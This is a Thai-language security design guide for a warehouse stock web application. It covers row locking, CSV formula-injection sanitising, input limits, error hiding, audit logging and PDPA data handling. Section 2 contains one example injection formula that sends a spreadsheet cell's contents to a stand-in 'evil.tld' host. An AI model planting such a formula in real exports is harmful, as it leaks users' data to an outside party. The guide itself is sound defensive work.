# ความปลอดภัยของ API, ความถูกต้องของข้อมูลสต็อก และ Audit Log

เอกสารนี้ครอบคลุมการป้องกันช่องโหว่ระดับข้อมูล (OWASP API Security), การทำงานพร้อมกันของผู้ใช้หลายคนบน PostgreSQL และการบันทึกประวัติตรวจสอบบนเว็บสาธารณะ

---

## 1. การป้องกัน Race Condition ตอนตัดสต็อกพร้อมกัน (Concurrency Locking)

เมื่อเปิดใช้งานออนไลน์บน `www.whrmk.co.th` พนักงานคลังหลายคนอาจยิงสแกนเบิกสินค้า (`OUTBOUND` หรือ `TRANSFER`) ล็อตเดียวกันในเสี้ยววินาทีเดียวกัน:

- **ปัญหา:** หากทำเพียง `SELECT quantity` มาเช็กใน Python แล้วค่อยลบค่า อาจเกิด **Time-of-Check to Time-of-Use (TOCTOU)** ทำให้ตัดสต็อกซ้ำจนยอดคงเหลือติดลบ
- **วิธีป้องกันมาตรฐานใน `stock_service.py`:**
  เมื่อรันบน **PostgreSQL** ให้ใช้ `.with_for_update()` ในคำสั่ง `select(StockBalance)` เพื่อล็อกแถวล็อตนั้นจนกว่า Transaction จะ `commit()` หรือ `rollback()`:
  ```python
  stmt = select(StockBalance).where(
      StockBalance.product_id == product.id,
      StockBalance.location_id == location_id,
      StockBalance.lot_number == lot_no,
  )
  if not is_sqlite:
      stmt = stmt.with_for_update()
  balance = session.exec(stmt).first()
  ```
- เพิ่ม `CheckConstraint("quantity >= 0", name="ck_stock_balance_non_negative")` ในตาราง `stock_balances` เป็นปราการด่านสุดท้ายในระดับฐานข้อมูล

---

## 2. การป้องกัน CSV Formula Injection (Excel Macro / DDE Exploit)

ระบบ WHRMK มีฟีเจอร์ **Export CSV** ในหน้าสินค้า, ยอดสต็อก และประวัติความเคลื่อนไหว ซึ่งผู้ดูแลระบบมักเปิดด้วย **Microsoft Excel**:

- **ความเสี่ยง:** หากมีผู้ไม่หวังดีกรอกข้อความที่ขึ้นต้นด้วย `=`, `+`, `-`, `@`, Tab (`\t`) หรือ Carriage Return (`\r`) ลงในช่อง *หมายเหตุ*, *เลขที่อ้างอิง*, หรือ *ชื่อคู่ค้า* (เช่น `=HYPERLINK("http://evil.tld?leak="&A1)`), Excel จะรันเป็นสูตรทันทีที่เปิดไฟล์
- **กฎการป้องกันใน `frontend/src/utils/format.ts` (`exportToCsv`):**
  ก่อนเขียนค่า String ลงเซลล์ CSV หากอักขระตัวแรกอยู่ในชุด `['=', '+', '-', '@', '\t', '\r']` (และไม่ใช่ตัวเลขติดลบจริง เช่น `-15`) **ต้องเติมเครื่องหมาย Single Quote (`'`) นำหน้าเสมอ**:
  ```ts
  const sanitizeFormula = (str: string): string => {
    if (/^[=+\-@\t\r]/.test(str) && !/^-\d+(\.\d+)?$/.test(str)) {
      return `'${str}`;
    }
    return str;
  };
  ```

---

## 3. การตรวจสอบข้อมูลขาเข้าและจำกัดขนาด Request (Input & Payload Hardening)

1. **Pydantic Strict Bounds:**
   - ทุกฟิลด์ตัวเลขต้องกำหนดขอบเขตชัดเจน เช่น `quantity: int = Field(ge=-1_000_000, le=1_000_000)`, `cost_price: float = Field(ge=0, le=100_000_000)`
   - ทุกฟิลด์ข้อความใน `*Create` / `*Update` ต้องมี `max_length` เสมอ (เช่น `sku` <= 64, `note` <= 500) และจำกัดจำนวนรายการสินค้าต่อ 1 บิล เช่น `items: list[...] = Field(min_length=1, max_length=200)` เพื่อป้องกัน Payload DoS
2. **จำกัดขนาด Request Body ที่ Nginx:**
   ตั้งค่า `client_max_body_size 2m;` ใน Nginx เพื่อป้องกันการยิง JSON ขนาดใหญ่ทำให้เซิร์ฟเวอร์หน่วยความจำเต็ม
3. **ป้องกัน SQL Injection 100%:**
   ใช้ Parameterized ORM ของ `SQLModel` / `SQLAlchemy` เท่านั้น ห้ามนำข้อความค้นหา `q` หรือ `barcode` ไปต่อ String (`f"SELECT ... {q}"`) เด็ดขาด
4. **จำกัดแหล่งโหลด `.env`:**
   ใน `backend/app/core/config.py` ต้องระบุ `load_dotenv(dotenv_path=Path(__file__).resolve().parents[2] / ".env")` เพื่อป้องกันการโหลดไฟล์ `.env` จากโฟลเดอร์นอกโปรเจคโดยไม่ตั้งใจ

---

## 4. การซ่อนข้อผิดพลาดภายใน & บันทึก Audit Trail

### Global Exception Handler (ห้ามหลุด Stack Trace)
ใน `backend/app/main.py` ต้องมี Handler ดักจับ Exception ที่ไม่คาดคิด เพื่อไม่ให้รายละเอียดโครงสร้างเซิร์ฟเวอร์หลุดออกไปหน้าเว็บ:
```python
@app.exception_handler(Exception)
async def unhandled_exception_handler(request: Request, exc: Exception):
    logger.exception("Unhandled error on %s %s", request.method, request.url.path)
    return JSONResponse(
        status_code=500,
        content={"detail": "เกิดข้อผิดพลาดภายในระบบ กรุณาลองใหม่อีกครั้งหรือติดต่อผู้ดูแลระบบ"},
    )
```

### Security Audit Logging
สำหรับระบบคลังสินค้าออนไลน์ ต้องมีบันทึกเหตุการณ์สำคัญ (`Security / Audit Log`) ที่ระบุ **ใคร (`user_id`/`username`), ทำอะไร (`action`), จาก IP ใด (`client_ip`), เมื่อใด (`timestamp UTC`)**:
- การเข้าสู่ระบบสำเร็จ, ล้มเหลว, และ Rate Limit (`LOGIN_SUCCESS`, `LOGIN_FAILED`, `LOGIN_RATE_LIMITED`, `LOGIN_INACTIVE_USER`)
- การเข้าสู่ระบบด้วย Google (`LOGIN_GOOGLE_SUCCESS`, `LOGIN_GOOGLE_DEV_TEST`, `LOGIN_GOOGLE_DENIED`, `LOGIN_GOOGLE_INVALID_TOKEN`)
- การสร้าง แก้ไขบทบาท (`admin` <-> `staff`) รีเซ็ตรหัสผ่าน เปลี่ยนอีเมล Google หรือระงับบัญชีผู้ใช้ (`USER_CREATED`, `USER_UPDATED`)
- การปรับปรุงยอดสต็อก (`STOCK_ADJUSTMENT`) และการแก้ไขราคาต้นทุนสินค้า (`PRODUCT_COST_UPDATED`)
- การจัดการใบงานผลิต/ค้างส่ง (`ORDER_CREATED`, `ORDER_UPDATED`, `ORDER_MILESTONE_ADDED`, `ORDER_DELETED`)

---

## 5. ความปลอดภัยของฐานข้อมูล ข้อมูลส่วนบุคคล (PDPA) และการสำรองข้อมูล

1. **หลักสิทธิ์ต่ำสุดของฐานข้อมูล (Database Least Privilege):**
   บัญชี PostgreSQL ที่ใช้ใน `DATABASE_URL` ของแอปพลิเคชันต้องเป็น User เฉพาะของแอปที่มีสิทธิ์เฉพาะ `SELECT, INSERT, UPDATE, DELETE` ใน Schema ของ `whrmk` เท่านั้น (ห้ามใช้ `postgres` superuser ในการรันเว็บจริง)
2. **การคุ้มครองข้อมูลติดต่อตามหลัก PDPA:**
   ข้อมูลชื่อ-นามสกุลพนักงาน เบอร์โทรศัพท์ อีเมล และที่อยู่ของคู่ค้า (`Suppliers` / `Users`) ถือเป็นข้อมูลส่วนบุคคล:
   - ต้องรับ-ส่งผ่าน HTTPS เท่านั้น
   - ห้ามพิมพ์รหัสผ่าน, JWT Token หรือข้อมูลส่วนบุคคลลงใน Application Console Log
   - ไฟล์สำรองฐานข้อมูล (`pg_dump`) ต้องเข้ารหัส (เช่น `gpg` / AES-256) ก่อนอัปโหลดเก็บไว้บน Cloud Object Storage และจำกัดสิทธิ์เฉพาะผู้ดูแลระบบสูงสุด
